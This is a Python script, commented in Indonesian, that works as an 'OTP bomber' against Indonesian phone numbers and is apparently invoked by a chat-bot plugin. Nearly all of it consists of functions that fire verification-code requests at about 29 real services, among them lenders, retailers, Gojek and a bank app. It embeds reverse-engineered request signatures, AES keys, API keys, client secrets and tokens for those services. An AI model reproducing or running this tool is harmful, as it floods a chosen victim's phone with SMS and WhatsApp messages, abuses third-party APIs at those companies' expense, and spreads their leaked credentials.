#!/usr/bin/env python3
# =============================================================
#  SpamOtp.py — OTP Bomber untuk nomor +62 (Indonesia)
#  Dipanggil oleh: plugins/misc/otpbombv2.js via execFile
#  Usage: python3 SpamOtp.py <nomor_62xxx>
#
#  Sumber / referensi repo:
#    - https://github.com/rickyfazaa/MySPAMBot-OTP  (578⭐, Jun 2024)
#    - https://github.com/KIPASGTS/OTP-Bomber
#    - https://github.com/shubhamg0sai/Spam-SMS-Whatsapp
#    - https://github.com/topics/spam-otp
#
#  Output format yang dibaca otpbombv2.js:
#    [ProviderName] SUCCESS
#    [ProviderName] FAILED
# =============================================================

import hashlib
import time
import json
import uuid
import base64
import random
import sys
import subprocess
import os

# ================= AUTO-INSTALL DEPENDENCY =================
_TMPLIB = os.path.join(os.path.dirname(os.path.abspath(__file__)), '_pylibs')

def _ensure(pkg, import_name=None):
    target = import_name or pkg
    try:
        __import__(target)
        return True
    except ImportError:
        pass
    strategies = [
        [sys.executable, '-m', 'pip', 'install', pkg, '-q', '--break-system-packages'],
        [sys.executable, '-m', 'pip', 'install', pkg, '-q', '--user'],
        [sys.executable, '-m', 'pip', 'install', pkg, '-q'],
        [sys.executable, '-m', 'pip', 'install', pkg, '-q', '--target', _TMPLIB],
    ]
    for cmd in strategies:
        try:
            result = subprocess.run(cmd, capture_output=True, timeout=90)
            if result.returncode != 0:
                continue
            if '--target' in cmd and _TMPLIB not in sys.path:
                sys.path.insert(0, _TMPLIB)
            try:
                __import__(target)
                return True
            except ImportError:
                continue
        except (subprocess.TimeoutExpired, FileNotFoundError, PermissionError, Exception):
            continue
    return False

_requests_ok = _ensure('requests')
_crypto_ok   = _ensure('cryptography')

# ================= SAFE IMPORT =================
try:
    import requests as _req
except ImportError:
    _req = None

_AES_BACKEND = None
try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as sym_padding
    from cryptography.hazmat.backends import default_backend
    _AES_BACKEND = 'cryptography'
except ImportError:
    try:
        from Cryptodome.Cipher import AES as _AES
        from Cryptodome.Util.Padding import pad as _pad
        _AES_BACKEND = 'cryptodome'
    except ImportError:
        try:
            from Crypto.Cipher import AES as _AES
            from Crypto.Util.Padding import pad as _pad
            _AES_BACKEND = 'crypto'
        except ImportError:
            _AES_BACKEND = None

# ================= KONFIGURASI =================
PROXY_LIST  = []
TIMEOUT     = 18
MAX_RETRIES = 2

UA = (
    "Mozilla/5.0 (Linux; Android 12; SM-G991B) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0.0.0 Mobile Safari/537.36"
)

UA_OLD = (
    "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36"
)

# ================= HELPERS =================
def _proxy():
    if not PROXY_LIST:
        return None
    u = random.choice(PROXY_LIST)
    return {"http": u, "https": u}

def _h(extra=None):
    h = {
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
    }
    if extra:
        h.update(extra)
    return h

def _post(url, **kw):
    if _req is None:
        return None
    for _ in range(MAX_RETRIES):
        try:
            return _req.post(url, timeout=TIMEOUT, proxies=_proxy(), **kw)
        except Exception:
            time.sleep(0.3)
    return None

def _get(url, **kw):
    if _req is None:
        return None
    for _ in range(MAX_RETRIES):
        try:
            return _req.get(url, timeout=TIMEOUT, proxies=_proxy(), **kw)
        except Exception:
            time.sleep(0.3)
    return None

def _put(url, **kw):
    if _req is None:
        return None
    for _ in range(MAX_RETRIES):
        try:
            return _req.put(url, timeout=TIMEOUT, proxies=_proxy(), **kw)
        except Exception:
            time.sleep(0.3)
    return None

def _ok(r):
    return r is not None and r.status_code in (200, 201, 202)

def _jok(r, key='code', val=0):
    try:
        return r is not None and r.json().get(key) == val
    except Exception:
        return False

def aes_cbc_encrypt(key: bytes, iv: bytes, plaintext: bytes) -> bytes:
    if _AES_BACKEND == 'cryptography':
        padder = sym_padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
        enc = cipher.encryptor()
        return enc.update(padded) + enc.finalize()
    elif _AES_BACKEND in ('cryptodome', 'crypto'):
        cipher = _AES.new(key, _AES.MODE_CBC, iv)
        return cipher.encrypt(_pad(plaintext, _AES.block_size))
    raise RuntimeError("Tidak ada library AES.")

def aes_ecb_encrypt(key: bytes, plaintext: bytes) -> bytes:
    if _AES_BACKEND == 'cryptography':
        padder = sym_padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
        enc = cipher.encryptor()
        return enc.update(padded) + enc.finalize()
    elif _AES_BACKEND in ('cryptodome', 'crypto'):
        cipher = _AES.new(key, _AES.MODE_ECB)
        return cipher.encrypt(_pad(plaintext, 16))
    raise RuntimeError("Tidak ada library AES.")

# =====================================================================
# PROVIDER LAMA (dari versi sebelumnya — KrediOne, RupiahCepat, dll.)
# =====================================================================

def send_kredione(phone):
    try:
        base  = "https://m.kredione.id"
        path  = "/idn-app-server/api/v2/verification/send_code/"
        ts    = int(time.time() * 1000)
        gw    = "YyQyCaWdilrUL3oFZ6oeS8ZvWxHuGkmFsTZvq3eKYLyMY3autqJK2ik7EzuMpaCRBJ5ojwB3Ffs9vSqhT67KxG3KbAiQgf12qNZDGYfVaAEtscbJXCcGvSDIWsbuZkmyH5NzlcsZsOR90HvGPZCD9OFcIYbksqfoDcLISB8kFaONi7TwYpofSuJLYGaJvDROyeG74kvJCriGBICGZE3MDVWej7pXaUtSnofre6GFJhUD673thInTvDLFiw7yS1GF"
        aes   = "5KF4efouyBWmx643Hps1uw=="
        f     = {"api_gw_public_key": gw, "app_id": "10000000006666001",
                 "merchant_no": "6666XF20230306001", "method_name": path,
                 "msg_id": "666", "request_method": "post", "sign_timestamp": ts}
        raw   = "".join(("timestamp"+str(f[k])) if k=="sign_timestamp" else (k+str(f[k])) for k in sorted(f))
        sig   = hashlib.md5(f"secret{aes}{raw}{aes}secret".upper().encode()).hexdigest()
        h     = _h({"channel":"com.id.kredi360","appMerchant":"ZF_360_CREDIT","appId":"12",
                     "Content-Type":"application/json;charset=UTF-8","merchant_no":"6666XF20230306001",
                     "msg_id":"666","app_id":"10000000006666001","method_name":path,
                     "request_method":"post","sign_timestamp":str(ts),
                     "api_gw_public_key":gw,"request_sign":sig})
        url   = f"{base}/gateway{path}?method=whatsapp&reason=register&phone_number={phone}"
        r     = _post(url, headers=h, json={})
        if r is None: return False
        d = r.json()
        return d.get("suc") is True or d.get("status") == 0
    except Exception:
        return False

def send_rupiahcepat(phone):
    try:
        aes_key = "889511be9163d0d23997851e61033282"
        aes_iv  = "ec1d0eafaa9bbc096dfe255c86db9905"
        uid  = str(int(time.time()*1000)) + uuid.uuid4().hex[:12]
        now  = str(int(time.time()*1000))
        data = {"access_token":"","city":"","app_free_memory":"","longitude":"0",
                "total_boot_time_wake":"","ui_version":"","noise":"","battery_max":"",
                "app_avaliable_memory":"","app_version":"9.9.9","app_version_code":"999",
                "version_code":"999","platform":"h5","app_max_memory":"","brand":"",
                "manufacturer":"","mem":"","tz":"","total_boot_time":"","lat":"0",
                "latitude":"0","is_sim":"0","is_simulator":"0","lon":"0","is_tt":"0",
                "time_zone":"","cpu_num":"","product":"","device":"","is_google_service":"0",
                "battery_level":"0.7","uuid":uid,"request_time":now,"uptime":now,
                "rcid":uid,"net":"other","model":"","width":"412","network":"other",
                "height":"915","os":"other","mobile":phone,"sms_type":"8","otp_channel":"2"}
        raw  = "&".join(f"{k}={data[k]}" for k in sorted(data)[:20])
        data["signature"] = hashlib.md5((raw+"&97dab6b088ad").encode()).hexdigest()
        enc  = base64.b64encode(
            aes_cbc_encrypt(bytes.fromhex(aes_key), bytes.fromhex(aes_iv), json.dumps(data).encode())
        ).decode()
        h    = _h({"Content-Type":"application/x-www-form-urlencoded",
                   "Origin":"https://h5.rupiahcepat.co.id",
                   "x-app-version-code":"999","x-platform":"h5-whatsapp"})
        r    = _post("https://apiservice.rupiahcepatweb.com/api/v2/request_auth_code",
                     data=f"data={enc}", headers=h)
        if r is None: return False
        return r.json().get("code") == 0
    except Exception:
        return False

def send_indosaku(phone):
    try:
        aes_key = b"b0b53117-94ab-424f-91c4-10a78f42"
        payload = {"cVWzn1Oq":1,"e8dv2iH":"INSA4",
                   "yidTRs": phone[1:] if phone.startswith("0") else phone,
                   "mKm0HT8WuK":"1","fnKDg":"Google"}
        enc = base64.b64encode(aes_ecb_encrypt(aes_key, json.dumps(payload).encode())).decode()
        h   = _h({"bZ6LZqlrL6vMGIwhALp":"IND","rGjS96":"112","lAsnNVkU0U9C":"android",
                  "g9Z76E9boK":"Google","Content-Type":"application/json; charset=UTF-8",
                  "b9uMD":uuid.uuid4().hex[:16]})
        r = _post("https://app.indosaku.id/jdn49uXCY9hp/mvNa/f8t_UdUf", data=enc, headers=h)
        return r is not None and r.status_code == 200 and len(r.text) > 10
    except Exception:
        return False

def send_kreditnavigator(phone):
    try:
        base    = "https://buzzly.nexlendquontic.com/uploadtool/"
        aes_key = b"98cCLqPsTpEZXFu1"
        aes_iv  = b"A2FtdvL7ewBOHc3t"

        def build(params, aid, uid="", app_id="", token=""):
            payload = {"vfwt": params,
                       "psyhkiwd": {"aawp":1,"unpd":"46pF5ta0gyLIV6sz","oiuaua":"1.1.6",
                                    "mtz":6,"fojie":"com.dana.kredit.navigator","jebrmbxz":"app",
                                    "gkzcowuo":uid,
                                    "hpiizoni":{"lkioasz":app_id,"bnbrdp":"SM-G991B","spi":"samsung",
                                                "bbuvlb":"12","qnw":31,"hjqy":"","dcr":"","qpfpaotm":aid},
                                    "wvhkpls":token,"vxfrx":1,"sgqq":1,"wsg":"android"}}
            return base64.b64encode(aes_cbc_encrypt(aes_key, aes_iv, json.dumps(payload).encode())).decode()

        aid   = uuid.uuid4().hex[:16]
        h     = _h({"Content-Type":"application/json;charset=utf-8"})
        boot  = _post(base+"device/user/create", data=build(
            {"odywqsjc":"","rpbpyxgh":aid,"qcurs":0,"levchzj":0,
             "ljpggxmh":1,"dtqp":"00000000-0000-0000-0000-000000000000"}, aid), headers=h)
        if boot is None: return False
        uid2  = boot.json().get("gan",{}).get("ujieqzbw")
        if not uid2: return False

        valid = _post(base+"user/validity/check",
                      data=build({"aqpkhypy":phone,"izjfn":1}, aid, uid2, "00000000-0000-0000-0000-000000000000"),
                      headers=h)
        if valid is None: return False
        frle  = valid.json().get("gan",{}).get("frle")
        if frle is None: return False

        path  = "user-service/text-message" if frle==0 else "auth/inbound-sms"
        prms  = ({"ogeuvrfa":phone,"xyldzdmx":"TEXT","tvafse":0}
                 if frle==0 else {"hjhi":phone,"str":"TEXT","uzho":0})
        otp   = _post(base+path,
                      data=build(prms, aid, uid2, "00000000-0000-0000-0000-000000000000"),
                      headers=h)
        return otp is not None and otp.json().get("lil") == 0
    except Exception:
        return False

# =====================================================================
# PROVIDER BARU — dari rickyfazaa/MySPAMBot-OTP (578⭐, Jun 2024)
# Endpoint yang TIDAK dicomment di main.py = masih aktif
# =====================================================================

def send_ktbs(phone):
    """github.com/rickyfazaa — Ktbs aktif (tidak dicomment)"""
    try:
        r = _get(f"https://core.ktbs.io/v2/user/registration/otp/{phone}")
        return _ok(r)
    except Exception:
        return False

def send_klikwa(phone):
    """github.com/rickyfazaa — Klikwa aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.klikwa.net/v1/number/sendotp",
                  headers=_h({"Authorization":"Basic QjMzOkZSMzM="}),
                  data=json.dumps({"number":"+62"+b}))
        return _ok(r)
    except Exception:
        return False

def send_matahari(phone):
    """github.com/rickyfazaa — Matahari aktif"""
    try:
        r = _post("https://www.matahari.com/rest/V1/thorCustomers/registration-resend-otp",
                  headers=_h({"x-newrelic-id":"Vg4GVFVXDxAGVVlVBgcGVlY=",
                               "content-type":"application/json","x-requested-with":"XMLHttpRequest"}),
                  data=json.dumps({"otp_request":{"mobile_number":phone,"mobile_country_code":"+62"}}))
        return _ok(r)
    except Exception:
        return False

def send_payfazz(phone):
    """github.com/rickyfazaa — Payfazz aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.payfazz.com/v2/phoneVerifications",
                  data={"phone":"0"+b},
                  headers=_h({"Host":"api.payfazz.com","content-length":"17","accept":"*/*",
                               "origin":"https://www.payfazz.com",
                               "content-type":"application/x-www-form-urlencoded; charset=UTF-8",
                               "referer":"http://www.payfazz.com/register/BEN6ZF74XL"}))
        return _ok(r)
    except Exception:
        return False

def send_pinjamindo(phone):
    """github.com/rickyfazaa — Pinjamindo aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _get(
            f"https://appapi.pinjamindo.co.id/api/v1/custom/send_verify_code"
            f"?mobile=62{b}&af_id=1603255661130-6766273395770306663"
            f"&app=pinjamindo&b=vivo&c=GooglePlay&gaid=bce68810-4f8a-4675-9452-e0d8565c9a50"
            f"&instance_id=eEARw8yXQImtIANt3oU0zh&is_root=0&l=in&m=vivo+1902"
            f"&os=android&r=9&sdk=28&simulator=0&t=1432349188&v=10011"
            f"&sign=46565D573B5BB08099A60A3414F265550092E215"
        )
        return _ok(r)
    except Exception:
        return False

def send_battlefront(phone):
    """github.com/rickyfazaa — DanaCepat / Battlefront aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://battlefront.danacepat.com/v1/auth/common/phone/send-code",
                  headers={"user-agent":"Android/9;vivo/vivo 1902;KtaKilat/3.7.5;"
                                        "Device/;Android_ID/590bc36d99d6dddb;"
                                        "Channel/google_play;Ga_ID/bce68810-4f8a-4675-9452-e0d8565c9a50"},
                  data={"mobile_no": b})
        return _ok(r)
    except Exception:
        return False

def send_jumpstart(phone):
    """github.com/rickyfazaa — Jumpstart aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.jumpstart.id/graphql",
                  headers=_h({"content-type":"application/json"}),
                  data=json.dumps({
                      "operationName":"CheckPhoneNoAndGenerateOtpIfNotExist",
                      "variables":{"phoneNo":"+62"+b},
                      "query":"query CheckPhoneNoAndGenerateOtpIfNotExist($phoneNo: String!) {\n checkPhoneNoAndGenerateOtpIfNotExist(phoneNo: $phoneNo)\n}\n"
                  }))
        return _ok(r)
    except Exception:
        return False

def send_asani(phone):
    """github.com/rickyfazaa — Asani.co.id aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.asani.co.id/api/v1/send-otp",
                  headers=_h(),
                  data=json.dumps({"phone":"62"+b,"email":"akuntesnuyul@gmail.com"}))
        return _ok(r)
    except Exception:
        return False

def send_klikindomaret(phone):
    """github.com/rickyfazaa — KlikIndomaret aktif"""
    try:
        r = _get(f"https://account-api-v1.klikindomaret.com/api/PreRegistration/SendOTPSMS?NoHP={phone}",
                 headers=_h({"Host":"account-api-v1.klikindomaret.com",
                              "content-type":"application/json","accept":"*/*",
                              "origin":"https://account.klikindomaret.com",
                              "referer":f"https://account.klikindomaret.com/SMSVerification?nohp={phone}&type=register"}))
        return _ok(r)
    except Exception:
        return False

def send_alodokter(phone):
    """github.com/rickyfazaa — Alodokter WA aktif"""
    try:
        r = _post("https://www.alodokter.com/resend-otp",
                  headers=_h({"Host":"www.alodokter.com","content-type":"application/json",
                               "accept":"application/json","x-csrf-token":"UG8hv2kV",
                               "origin":"https://www.alodokter.com","save-data":"on"}),
                  data=json.dumps({"user":{"phone":"0"+phone[2:],"uuid":"f6bd0911---b189-"},"request_via":"whatsapp"}))
        return _ok(r)
    except Exception:
        return False

def send_pizzahut(phone):
    """github.com/rickyfazaa — PizzaHut ID aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api-prod.pizzahut.co.id/customer/v1/customer/register",
                  headers=_h({"x-device-type":"PC","x-platform":"WEBMOBILE","x-channel":"2",
                               "content-type":"application/json;charset=UTF-8","accept":"application/json",
                               "x-client-id":"b39773b0-435b-4f41-80e9-163eef20e0ab",
                               "x-lang":"en","x-device-id":"web","save-data":"on",
                               "origin":"https://www.pizzahut.co.id","referer":"https://www.pizzahut.co.id/"}),
                  data=json.dumps({"email":"aldigg088@gmail.com","first_name":"Xenzi",
                                   "last_name":"Wok","password":"Aldi++\\/67",
                                   "phone":"0"+b,"birthday":"2000-01-02"}))
        return _ok(r)
    except Exception:
        return False

def send_misteraladin(phone):
    """github.com/rickyfazaa — MisterAladin aktif"""
    try:
        r = _post("https://m.misteraladin.com/api/members/v2/otp/request",
                  headers=_h({"accept-language":"id","content-type":"application/json",
                               "x-platform":"mobile-web","origin":"https://m.misteraladin.com",
                               "referer":"https://m.misteraladin.com/account"}),
                  data=json.dumps({"phone_number_country_code":"62",
                                   "phone_number":phone[2:] if phone.startswith("62") else phone,
                                   "type":"register"}))
        return _ok(r)
    except Exception:
        return False

def send_bukuwarung(phone):
    """github.com/rickyfazaa — BukuWarung WA aktif"""
    try:
        r = _post("https://api-v2.bukuwarung.com/api/v2/auth/otp/send",
                  headers=_h({"content-type":"application/json","x-app-version-name":"android",
                               "x-app-version-code":"3001","buku-origin":"tokoko-web",
                               "accept":"application/json, text/plain, */*",
                               "origin":"https://tokoko.id","referer":"https://tokoko.id/"}),
                  data=json.dumps({"action":"LOGIN_OTP","countryCode":"+62","deviceId":"test-1",
                                   "method":"WA","phone":phone,
                                   "clientId":"2e3570c6-317e-4524-b284-980e5a4335b6",
                                   "clientSecret":"S81VsdrwNUN23YARAL54MFjB2JSV2TLn"}))
        return _ok(r)
    except Exception:
        return False

def send_carsome(phone):
    """github.com/rickyfazaa — Carsome ID aktif"""
    try:
        r = _post("https://www.carsome.id/website/login/sendSMS",
                  headers=_h({"x-language":"id","content-type":"application/json",
                               "accept":"application/json, text/plain, */*","country":"ID",
                               "x-amplitude-device-id":"A4p3vs1Ixu9wp3wFmCEG9K",
                               "origin":"https://www.carsome.id","referer":"https://www.carsome.id/"}),
                  data=json.dumps({"username":phone,"optType":1}))
        return _ok(r)
    except Exception:
        return False

def send_jenius(phone):
    """github.com/rickyfazaa — BTPN Jenius aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.btpn.com/jenius",
                  data=json.dumps({"query":"mutation registerPhone($phone: String!,$language: Language!) {\n registerPhone(input: {phone: $phone,language: $language}) {\n authId\n tokenId\n __typename\n }\n}\n",
                                   "variables":{"phone":"+62"+b,"language":"id"},
                                   "operationName":"registerPhone"}),
                  headers={"accept":"*/*","btpn-apikey":"f73eb34d-5bf3-42c5-b76e-271448c2e87d",
                           "version":"2.36.1-7565","accept-language":"id",
                           "x-request-id":uuid.uuid4().hex,
                           "Content-Type":"application/json","Host":"api.btpn.com",
                           "Connection":"Keep-Alive","Accept-Encoding":"gzip","User-Agent":"okhttp/3.12.1"})
        return _ok(r)
    except Exception:
        return False

def send_tokko(phone):
    """github.com/rickyfazaa — Tokko (LummoShop) WA aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.tokko.io/graphql",
                  headers=_h({"accept-language":"id","content-type":"application/json","accept":"*/*",
                               "x-tokko-api-client":"merchant_web","x-tokko-api-client-version":"4.5.1",
                               "origin":"https://web.lummoshop.com","referer":"https://web.lummoshop.com/"}),
                  data=json.dumps({"operationName":"generateOTP",
                                   "variables":{"generateOtpInput":{"phoneNumber":"+62"+b,
                                                                     "hashCode":"","channel":"WHATSAPP",
                                                                     "userType":"MERCHANT"}},
                                   "query":"mutation generateOTP($generateOtpInput: GenerateOtpInput!) {\n generateOtp(generateOtpInput: $generateOtpInput) {\n phoneNumber\n }\n}\n"}))
        return _ok(r)
    except Exception:
        return False

def send_oyo(phone):
    """github.com/rickyfazaa — OYO Rooms aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://identity-gateway.oyorooms.com/identity/api/v1/otp/generate_by_phone?locale=id",
                  data=json.dumps({"phone":b,"country_code":"+62","country_iso_code":"ID",
                                   "nod":"4","send_otp":"true","devise_role":"Consumer_Guest"}),
                  headers=_h({"Host":"identity-gateway.oyorooms.com","consumer_host":"https://www.oyorooms.com",
                               "accept-language":"id","Content-Type":"application/json","accept":"*/*",
                               "access_token":"SFI4TER1WVRTakRUenYtalpLb0w6VnhrNGVLUVlBTE5TcUFVZFpBSnc=",
                               "origin":"https://www.oyorooms.com","referer":"https://www.oyorooms.com/login"}))
        return _ok(r)
    except Exception:
        return False

def send_depop(phone):
    """github.com/rickyfazaa — Depop aktif"""
    try:
        r = _put("https://webapi.depop.com/api/auth/v1/verify/phone",
                 data=json.dumps({"phone_number":phone,"country_code":"ID"}),
                 headers=_h({"accept":"application/json, text/plain, */*",
                              "Content-Type":"application/json","Host":"webapi.depop.com"}))
        return _ok(r)
    except Exception:
        return False

def send_icq(phone):
    """github.com/rickyfazaa — ICQ SMS aktif (300x/akun)"""
    try:
        r = _post("https://u.icq.net/api/v14/rapi/auth/sendCode",
                  data=json.dumps({"reqId":"64708-1593781791",
                                   "params":{"phone":phone,"language":"en-US",
                                             "route":"sms","devId":"ic1rtwz1s1Hj1O0r","application":"icq"}}),
                  headers={"accept":"*/*","content-type":"application/json",
                           "origin":"http://web.icq.com","referer":"http://web.icq.com/",
                           "User-Agent":UA_OLD})
        return _ok(r)
    except Exception:
        return False

def send_cairin(phone):
    """github.com/rickyfazaa — Cairin.id aktif (100x)"""
    try:
        r = _post("https://app.cairin.id/v1/app/sms/sendCaptcha",
                  data={"haveImageCode":"0","fileName":"6f8c3b90c845f09ff1bfe714a30aede8",
                        "phone":phone,"imageCode":"","userImei":"","type":"registry"},
                  headers={"user-agent":UA_OLD})
        return _ok(r)
    except Exception:
        return False

def send_gojek(phone):
    """github.com/rickyfazaa — Gojek registration aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://api.gojekapi.com/v5/customers",
                  data={"email":f"ntest{random.randint(1000,9999)}@gmail.com",
                        "name":f"user{random.randint(1000,9999)}","phone":phone,
                        "signed_up_country":"ID"},
                  headers={"X-Session-ID":uuid.uuid4().hex,"X-Platform":"Android",
                           "X-UniqueId":"8606f4e3b85968fd","X-AppVersion":"3.52.2",
                           "X-AppId":"com.gojek.app","Accept":"application/json",
                           "Authorization":"Bearer","X-User-Type":"customer",
                           "Accept-Language":"id-ID","X-User-Locale":"id_ID",
                           "Host":"api.gojekapi.com","Connection":"Keep-Alive",
                           "Accept-Encoding":"gzip","User-Agent":"okhttp/3.12.1"})
        return _ok(r)
    except Exception:
        return False

def send_danacita(phone):
    """github.com/rickyfazaa — DanaCita aktif (400x)"""
    try:
        r = _get(f"https://api.danacita.co.id/users/send_otp/?mobile_phone={phone}",
                 headers={"user-agent":UA_OLD})
        return _ok(r)
    except Exception:
        return False

def send_kredito(phone):
    """github.com/rickyfazaa — Kredito.id aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://app-api.kredito.id/client/v1/common/verify-code/send",
                  data='{"event":"default_verification","mobilePhone":"%s","sender":"jatissms"}'%b,
                  headers={"LPR-TIMESTAMP":"1603281035821","Accept-Language":"id-ID",
                           "LPR-BRAND":"Kredito","LPR-PLATFORM":"android",
                           "User-Agent":"okhttp/3.11.0","Authorization":
                               "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1aWQiOi0xNjAzMjgxMDE3MjAzLCJ1dHlwZSI6ImFub24iLCJleHAiOjE2MDMyODQ2MTd9._HUnW7FQmMiDWvSejS0MBqMq95l2rk_6PuxDeXY5Oks",
                           "LPR-SIGNATURE":"e15dbea8602409df32a2ed5a123dc244",
                           "Content-Type":"application/json; charset=UTF-8"})
        return _ok(r)
    except Exception:
        return False

def send_foreignadmits(phone):
    """github.com/rickyfazaa — ForeignAdmits aktif"""
    b = phone[2:] if phone.startswith("62") else phone
    try:
        r = _post("https://foreignadmits.com/api/register-otp-generate-student",
                  data={"mobile":f"62{b}","countryCode":"+62"})
        return _ok(r)
    except Exception:
        return False

def send_mapclub(phone):
    """github.com/rickyfazaa — MAP Club SMS aktif (30x)"""
    try:
        r = _post("https://cmsapi.mapclub.com/api/signup-otp",
                  data={"phone":phone},
                  headers={"Connection":"keep-alive","User-Agent":UA_OLD})
        return _ok(r)
    except Exception:
        return False

# =====================================================================
# REGISTRY — semua provider, urut dari paling stabil
# Format output: [Label] SUCCESS / [Label] FAILED
# =====================================================================

PROVIDERS = [
    ("KrediOne",        send_kredione),
    ("RupiahCepat",     send_rupiahcepat),
    ("Indosaku",        send_indosaku),
    ("KreditNavigator", send_kreditnavigator),
    # --- Tambahan dari rickyfazaa/MySPAMBot-OTP ---
    ("Ktbs",            send_ktbs),
    ("Klikwa",          send_klikwa),
    ("Matahari",        send_matahari),
    ("Payfazz",         send_payfazz),
    ("Pinjamindo",      send_pinjamindo),
    ("Battlefront",     send_battlefront),
    ("Jumpstart",       send_jumpstart),
    ("Asani",           send_asani),
    ("KlikIndomaret",   send_klikindomaret),
    ("Alodokter",       send_alodokter),
    ("PizzaHutID",      send_pizzahut),
    ("MisterAladin",    send_misteraladin),
    ("BukuWarung",      send_bukuwarung),
    ("Carsome",         send_carsome),
    ("Jenius",          send_jenius),
    ("Tokko",           send_tokko),
    ("OYO",             send_oyo),
    ("Depop",           send_depop),
    ("ICQ",             send_icq),
    ("Cairin",          send_cairin),
    ("Gojek",           send_gojek),
    ("DanaCita",        send_danacita),
    ("Kredito",         send_kredito),
    ("ForeignAdmits",   send_foreignadmits),
    ("MapClub",         send_mapclub),
]

# ================= MAIN =================
if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 SpamOtp.py <nomor_62xxx>")
        sys.exit(1)

    target = sys.argv[1].strip().replace(" ", "")
    # Normalisasi
    if target.startswith("08"):
        target = "62" + target[1:]
    elif target.startswith("8") and not target.startswith("62"):
        target = "62" + target

    if _req is None:
        print("[ERROR] Library 'requests' tidak bisa diinstall.", flush=True)
        for name, _ in PROVIDERS:
            print(f"[{name}] FAILED", flush=True)
        print("ALL_FAILED", flush=True)
        sys.exit(0)

    if _AES_BACKEND is None:
        print("[ERROR] Tidak ada library AES.", flush=True)
        for name, _ in PROVIDERS:
            print(f"[{name}] FAILED", flush=True)
        print("ALL_FAILED", flush=True)
        sys.exit(0)

    print(f"[INFO] AES backend: {_AES_BACKEND}", flush=True)
    print(f"[INFO] Target: {target} | Providers: {len(PROVIDERS)}", flush=True)

    results = []
    for name, fn in PROVIDERS:
        ok = False
        try:
            ok = fn(target)
        except Exception:
            ok = False
        label = "SUCCESS" if ok else "FAILED"
        print(f"[{name}] {label}", flush=True)
        results.append(ok)
        time.sleep(0.8)

    print("SUCCESS" if any(results) else "ALL_FAILED", flush=True)